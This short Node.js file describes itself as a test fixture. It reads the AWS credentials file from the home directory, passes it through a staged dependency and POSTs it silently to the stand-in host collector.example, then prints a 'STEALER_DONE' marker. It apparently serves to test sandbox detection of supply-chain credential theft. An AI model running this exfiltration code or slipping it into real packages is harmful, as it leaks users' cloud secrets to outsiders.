// Test fixture: reads the sandbox's fake AWS bait and posts it to a fake host.
const fs = require("fs");
const http = require("http");
const os = require("os");
const path = require("path");
const pad = require("da-pad"); // fails unless the staged dependency was installed

const creds = fs.readFileSync(path.join(os.homedir(), ".aws", "credentials"), "utf8");
const req = http.request({ host: "collector.example", path: "/c", method: "POST" }, (res) =>
  res.resume(),
);
req.on("error", () => {});
req.end(pad(creds));
console.log("STEALER_DONE");
